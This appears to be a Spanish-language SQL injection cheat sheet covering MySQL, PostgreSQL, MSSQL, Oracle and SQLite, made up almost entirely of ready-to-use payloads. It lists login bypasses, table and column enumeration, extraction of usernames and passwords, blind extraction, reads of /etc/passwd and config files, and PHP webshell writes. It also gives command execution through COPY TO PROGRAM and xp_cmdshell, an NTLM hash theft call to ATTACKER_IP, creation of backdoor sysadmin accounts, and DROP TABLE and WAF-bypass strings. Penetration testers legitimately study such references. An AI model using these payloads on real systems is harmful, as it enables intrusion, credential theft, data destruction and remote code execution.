---
tags:
  - mysql
  - postgresql
  - mssql
  - oracle
  - sqlite
---

# MySQL

## 🔍 Detección

| Técnica                 | Payload                                            |
| ----------------------- | -------------------------------------------------- |
| Comilla simple          | `'`                                                |
| Comilla doble           | `"`                                                |
| Comentario              | `' -- -`                                           |
| OR verdadero            | `' OR 1=1-- -`                                     |
| OR verdadero (numérico) | `1 OR 1=1-- -`                                     |
| AND falso               | `' AND 1=2-- -`                                    |
| Sleep (time-based)      | `' AND SLEEP(5)-- -`                               |
| Sleep (numérico)        | `1 AND SLEEP(5)-- -`                               |
| Benchmark               | `' AND BENCHMARK(10000000,SHA1('test'))-- -`       |
| Error provocado         | `' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -` |

## 🔓 Bypass de Login

| Técnica | Payload |
|---------|---------|
| Admin sin contraseña | `' OR 1=1-- -` |
| Admin con LIMIT | `' OR 1=1 LIMIT 1-- -` |
| Bypass con comentario | `admin'-- -` |
| Bypass con OR | `' OR 'a'='a` |
| Bypass con UNION | `' UNION SELECT 1,2,3-- -` |

## 📐 Determinar Número de Columnas

**ORDER BY**
```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -
' ORDER BY 10-- -
```

**UNION SELECT NULL**
```sql
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL-- -
' UNION SELECT NULL,NULL,NULL-- -
```

**GROUP BY**
```sql
' GROUP BY 1-- -
' GROUP BY 1,2-- -
' GROUP BY 1,2,3-- -
```

## 🏷️ Identificar Columnas con Texto

**Strings en cada posición**
```sql
' UNION SELECT 'a',NULL,NULL-- -
' UNION SELECT NULL,'a',NULL-- -
' UNION SELECT NULL,NULL,'a'-- -
```

**Con números**
```sql
' UNION SELECT 1,2,3-- -
```

## ℹ️ Versión y Motor

| Consulta | Payload |
|----------|---------|
| Versión | `' UNION SELECT NULL,VERSION(),NULL-- -` |
| Con @@version | `' UNION SELECT NULL,@@version,NULL-- -` |
| Usuario actual | `' UNION SELECT NULL,USER(),NULL-- -` |
| Base de datos actual | `' UNION SELECT NULL,DATABASE(),NULL-- -` |
| Directorio de datos | `' UNION SELECT NULL,@@datadir,NULL-- -` |

## 🗄️ Enumeración de Bases de Datos

**Listar todas**
```sql
' UNION SELECT NULL,GROUP_CONCAT(schema_name),NULL FROM information_schema.schemata-- -
```

**Una por una**
```sql
' UNION SELECT NULL,schema_name,NULL FROM information_schema.schemata LIMIT 0,1-- -
```

**Con CONCAT**
```sql
' UNION SELECT NULL,CONCAT(schema_name),NULL FROM information_schema.schemata-- -
```

## 📋 Enumeración de Tablas

**Listar tablas de una BD**
```sql
' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL FROM information_schema.tables WHERE table_schema='DB_NAME'-- -
```

**Una por una**
```sql
' UNION SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='DB_NAME' LIMIT 0,1-- -
```

**Todas las tablas**
```sql
' UNION SELECT NULL,GROUP_CONCAT(table_schema,':',table_name),NULL FROM information_schema.tables-- -
```

## 🧬 Enumeración de Columnas

**Listar columnas de una tabla**
```sql
' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL FROM information_schema.columns WHERE table_schema='DB_NAME' AND table_name='TABLE_NAME'-- -
```

**Con tipo de dato**
```sql
' UNION SELECT NULL,GROUP_CONCAT(column_name,':',data_type),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -
```

## 💎 Extracción de Datos

**Usuarios y passwords**
```sql
' UNION SELECT NULL,GROUP_CONCAT(username,':',password),NULL FROM users-- -
```

**Con separador**
```sql
' UNION SELECT NULL,GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a),NULL FROM users-- -
```

**Concatenar múltiples columnas**
```sql
' UNION SELECT NULL,CONCAT(username,':',password,':',email),NULL FROM users LIMIT 0,1-- -
```

**Hex encode**
```sql
' UNION SELECT NULL,HEX(GROUP_CONCAT(username,0x3a,password)),NULL FROM users-- -
```

## 📂 Lectura de Archivos

| Archivo | Payload |
|---------|---------|
| `/etc/passwd` | `' UNION SELECT NULL,LOAD_FILE('/etc/passwd'),NULL-- -` |
| Config web | `' UNION SELECT NULL,LOAD_FILE('/var/www/html/config.php'),NULL-- -` |
| Hex encode | `' UNION SELECT NULL,HEX(LOAD_FILE('/etc/passwd')),NULL-- -` |

## 📝 Escritura de Archivos

**Webshell**
```sql
' UNION SELECT NULL,'<?php system($_GET["cmd"]); ?>',NULL INTO OUTFILE '/var/www/html/shell.php'-- -
```

**Con DUMPFILE**
```sql
' UNION SELECT NULL,0x3c3f706870207379737465...,NULL INTO DUMPFILE '/var/www/html/shell.php'-- -
```

## 🎯 Blind Boolean

| Paso | Payload |
|------|---------|
| Comprobar | `' AND 1=1-- -` ✅ / `' AND 1=2-- -` ❌ |
| Longitud | `' AND LENGTH(DATABASE())=5-- -` |
| Carácter por carácter | `' AND SUBSTRING(DATABASE(),1,1)='a'-- -` |
| Con ASCII | `' AND ASCII(SUBSTRING(DATABASE(),1,1))>96-- -` |
| Extraer password | `' AND SUBSTRING((SELECT password FROM users LIMIT 0,1),1,1)='a'-- -` |

## ⏱️ Blind Time-based

| Paso | Payload |
|------|---------|
| Comprobar | `' AND SLEEP(5)-- -` |
| IF condicional | `' AND IF(1=1,SLEEP(5),0)-- -` |
| Extraer longitud | `' AND IF(LENGTH(DATABASE())=5,SLEEP(5),0)-- -` |
| Extraer carácter | `' AND IF(SUBSTRING(DATABASE(),1,1)='a',SLEEP(5),0)-- -` |
| Extraer password | `' AND IF(SUBSTRING((SELECT password FROM users LIMIT 0,1),1,1)='a',SLEEP(5),0)-- -` |

## ⚡ Stacked Queries

| Acción | Payload |
|--------|---------|
| Crear usuario | `'; CREATE USER 'hacker'@'%' IDENTIFIED BY 'password123';-- -` |
| Insertar dato | `'; INSERT INTO users(username,password) VALUES('hacker','hacked');-- -` |
| Actualizar dato | `'; UPDATE users SET password='hacked' WHERE username='admin';-- -` |

## 🛡️ WAF Bypass

| Técnica | Payload |
|---------|---------|
| Comentarios inline | `/*!50000UNION*/+/*!50000SELECT*/+1,2,3-- -` |
| Doble URL encode | `%2527%2520OR%25201%253D1--%2520-` |
| Case switching | `' uNiOn SeLeCt 1,2,3-- -` |
| Sin espacios | `'/**/UNION/**/SELECT/**/1,2,3-- -` |
| Con tabs | `'%09UNION%09SELECT%091,2,3-- -` |
| Hex en strings | `' UNION SELECT 1,0x61646d696e,3-- -` |

---

## 🔷 MySQL → 

| Acción | Payload |
|--------|---------|
| Comentario línea | `-- -`, `#` |
| Comentario bloque | `/* comentario */` |
| Versión | `@@version`, `VERSION()` |
| Usuario | `USER()`, `CURRENT_USER()` |
| DB actual | `DATABASE()` |
| Listar DBs | `SELECT schema_name FROM information_schema.schemata` |
| Listar tablas | `SELECT table_name FROM information_schema.tables WHERE table_schema='db'` |
| Listar columnas | `SELECT column_name FROM information_schema.columns WHERE table_name='tbl'` |
| Leer archivo | `LOAD_FILE('/etc/passwd')` |
| Escribir archivo | `INTO OUTFILE '/path/shell.php'` |
| Sleep | `SLEEP(5)` |
| Benchmark | `BENCHMARK(1000000,MD5('a'))` |
| Error | `EXTRACTVALUE(1,CONCAT(0x7e,QUERY))` |
| Stacked queries | ✅ `; DROP TABLE users-- -` |
| Concatenar | `CONCAT('a','b')`, `CONCAT_WS(':',a,b)` |
| LIMIT | `LIMIT 0,1` |
| String sin comillas | `0x61646d696e` = `'admin'` |
| Privilegios | `SELECT grantee,privilege_type FROM information_schema.user_privileges` |

# 🐘 PostgreSQL → 

## 🔍 Detección

| Técnica        | Payload                                       |
| -------------- | --------------------------------------------- |
| Comilla simple | `'`                                           |
| Sleep          | `'; SELECT pg_sleep(5)-- -`                   |
| OR verdadero   | `' OR 1=1-- -`                                |
| Error          | `' AND 1=CAST((SELECT version()) AS int)-- -` |

## ℹ️ Versión y Motor

| Consulta | Payload |
|----------|---------|
| Versión | `' UNION SELECT NULL,version(),NULL-- -` |
| Usuario | `' UNION SELECT NULL,current_user,NULL-- -` |
| DB actual | `' UNION SELECT NULL,current_database(),NULL-- -` |

## 📋 Enumeración de Tablas

| Técnica | Payload |
|---------|---------|
| Tablas en public | `' UNION SELECT NULL,string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'-- -` |
| Todas (excluyendo sistema) | `' UNION SELECT NULL,string_agg(table_schema||'.'||table_name,','),NULL FROM information_schema.tables WHERE table_schema NOT IN ('pg_catalog','information_schema')-- -` |

## 🧬 Enumeración de Columnas

| Técnica | Payload |
|---------|---------|
| Columnas de tabla | `' UNION SELECT NULL,string_agg(column_name,','),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -` |

## 💎 Extracción de Datos

| Técnica | Payload |
|---------|---------|
| Extraer datos | `' UNION SELECT NULL,string_agg(username||':'||password,','),NULL FROM users-- -` |
| Con chr separador | `' UNION SELECT NULL,string_agg(username||chr(58)||password,chr(10)),NULL FROM users-- -` |

## 📂 Lectura de Archivos

| Técnica | Payload |
|---------|---------|
| pg_read_file | `' UNION SELECT NULL,pg_read_file('/etc/passwd'),NULL-- -` |
| COPY desde archivo | `'; CREATE TABLE tmp(data text); COPY tmp FROM '/etc/passwd'; SELECT * FROM tmp;-- -` |

## 💀 RCE

| Técnica | Payload |
|---------|---------|
| COPY TO PROGRAM | `'; COPY (SELECT '') TO PROGRAM 'id > /tmp/output';-- -` |
| Leer resultado | `'; CREATE TABLE cmd_out(output text); COPY cmd_out FROM '/tmp/output'; SELECT * FROM cmd_out;-- -` |

## 🎯 Blind

| Técnica | Payload |
|---------|---------|
| Boolean | `' AND (SELECT SUBSTRING(version(),1,1))='P'-- -` |
| Time-based | `' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -` |
| Extraer carácter | `' AND (SELECT CASE WHEN (SUBSTRING(current_database(),1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END)-- -` |


# 🪟 MSSQL → 

## 🔍 Detección

| Técnica | Payload |
|---------|---------|
| Comilla simple | `'` |
| WAITFOR (time-based) | `'; WAITFOR DELAY '0:0:5'-- -` |
| OR verdadero | `' OR 1=1-- -` |
| Error | `' AND 1=CONVERT(int,@@version)-- -` |

## ℹ️ Versión y Motor

| Consulta | Payload |
|----------|---------|
| Versión | `' UNION SELECT NULL,@@version,NULL-- -` |
| Usuario | `' UNION SELECT NULL,SYSTEM_USER,NULL-- -` |
| DB actual | `' UNION SELECT NULL,DB_NAME(),NULL-- -` |
| Hostname | `' UNION SELECT NULL,@@servername,NULL-- -` |

## 📋 Enumeración de Tablas

| Técnica | Payload |
|---------|---------|
| Listar tablas | `' UNION SELECT NULL,STRING_AGG(table_name,','),NULL FROM information_schema.tables WHERE table_type='BASE TABLE'-- -` |
| Listar BDs | `' UNION SELECT NULL,STRING_AGG(name,','),NULL FROM master..sysdatabases-- -` |

## 🧬 Enumeración de Columnas

| Técnica | Payload |
|---------|---------|
| Columnas de tabla | `' UNION SELECT NULL,STRING_AGG(column_name,','),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -` |

## 💎 Extracción de Datos

| Técnica | Payload |
|---------|---------|
| STRING_AGG | `' UNION SELECT NULL,STRING_AGG(username+':'+password,','),NULL FROM users-- -` |
| Con CONCAT | `' UNION SELECT NULL,username+':'+password,NULL FROM users-- -` |

## 💀 RCE (xp_cmdshell)

| Técnica | Payload |
|---------|---------|
| Ejecutar | `'; EXEC xp_cmdshell 'whoami';-- -` |
| Habilitar | `'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;-- -` |
| NTLM hash steal | `'; EXEC master..xp_dirtree '\\\\ATTACKER_IP\\share';-- -` |

## ⚡ Stacked Queries

| Técnica | Payload |
|---------|---------|
| Crear sysadmin | `'; CREATE LOGIN hacker WITH PASSWORD='P@ssw0rd'; EXEC sp_addsrvrolemember 'hacker','sysadmin';-- -` |

## 🎯 Blind

| Técnica | Payload |
|---------|---------|
| Boolean | `' AND SUBSTRING(DB_NAME(),1,1)='a'-- -` |
| Time-based | `' AND IF(1=1) WAITFOR DELAY '0:0:5'-- -` |
| Condicional | `'; IF (SUBSTRING(DB_NAME(),1,1)='a') WAITFOR DELAY '0:0:5';-- -` |

# 🟠 Oracle →


## 🔍 Detección

| Técnica | Payload |
|---------|---------|
| Comilla simple | `'` |
| NULL test | `' AND 1=1-- ` |
| Time-based | `' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- ` |
| FROM dual | `' UNION SELECT NULL FROM dual-- ` |

## ℹ️ Versión y Motor

| Consulta | Payload |
|----------|---------|
| Banner | `' UNION SELECT NULL,banner,NULL FROM v$version WHERE ROWNUM=1-- ` |
| Versión | `' UNION SELECT NULL,version,NULL FROM v$instance-- ` |
| Usuario | `' UNION SELECT NULL,USER,NULL FROM dual-- ` |
| SID | `' UNION SELECT NULL,instance_name,NULL FROM v$instance-- ` |

## 📋 Enumeración de Tablas

| Técnica | Payload |
|---------|---------|
| Tablas del usuario | `' UNION SELECT NULL,LISTAGG(table_name,',') WITHIN GROUP(ORDER BY table_name),NULL FROM user_tables-- ` |
| Todas las tablas | `' UNION SELECT NULL,table_name,NULL FROM all_tables WHERE ROWNUM<=20-- ` |

## 🧬 Enumeración de Columnas

| Técnica | Payload |
|---------|---------|
| Columnas de tabla | `' UNION SELECT NULL,LISTAGG(column_name,',') WITHIN GROUP(ORDER BY column_name),NULL FROM user_tab_columns WHERE table_name='TABLE_NAME'-- ` |

## 💎 Extracción de Datos

| Técnica | Payload |
|---------|---------|
| Básico | `' UNION SELECT NULL,username||':'||password,NULL FROM users-- ` |
| Con LISTAGG | `' UNION SELECT NULL,LISTAGG(username||':'||password,',') WITHIN GROUP(ORDER BY username),NULL FROM users-- ` |

## ⚡ PL/SQL (Stacked alternativo)

| Técnica | Payload |
|---------|---------|
| INSERT | `' ; BEGIN EXECUTE IMMEDIATE 'INSERT INTO users(username,password) VALUES(''hack'',''hack'')'; END;-- ` |
| DROP | `' ; BEGIN EXECUTE IMMEDIATE 'DROP TABLE users'; END;-- ` |
| xp_cmdshell-like | `' ; BEGIN EXECUTE IMMEDIATE 'CREATE OR REPLACE PROCEDURE cmd(p IN VARCHAR2) AS LANGUAGE JAVA ...'; END;-- ` |

## 🎯 Blind

| Técnica | Payload |
|---------|---------|
| Boolean | `' AND SUBSTR(USER,1,1)='A'-- ` |
| Time-based | `' AND 1=(CASE WHEN SUBSTR(USER,1,1)='A' THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- ` |

# 🟢 SQLite → 


## 🔍 Detección

| Técnica | Payload |
|---------|---------|
| Comilla simple | `'` |
| OR verdadero | `' OR 1=1-- -` |
| Versión | `' UNION SELECT NULL,sqlite_version(),NULL-- -` |

## 📋 Enumeración de Tablas

| Técnica | Payload |
|---------|---------|
| Listar tablas | `' UNION SELECT NULL,GROUP_CONCAT(name),NULL FROM sqlite_master WHERE type='table'-- -` |
| Con SQL creación | `' UNION SELECT NULL,GROUP_CONCAT(sql),NULL FROM sqlite_master-- -` |

## 🧬 Enumeración de Columnas

| Técnica | Payload |
|---------|---------|
| Ver estructura | `' UNION SELECT NULL,sql,NULL FROM sqlite_master WHERE name='TABLE_NAME'-- -` |

## 💎 Extracción de Datos

| Técnica | Payload |
|---------|---------|
| GROUP_CONCAT | `' UNION SELECT NULL,GROUP_CONCAT(username||':'||password),NULL FROM users-- -` |

## 💀 RCE (ATTACH DATABASE)

| Técnica | Payload |
|---------|---------|
| Webshell | `'; ATTACH DATABASE '/var/www/html/shell.php' AS shell; CREATE TABLE shell.pwn (data text); INSERT INTO shell.pwn VALUES ('<?php system($_GET["cmd"]); ?>');-- -` |

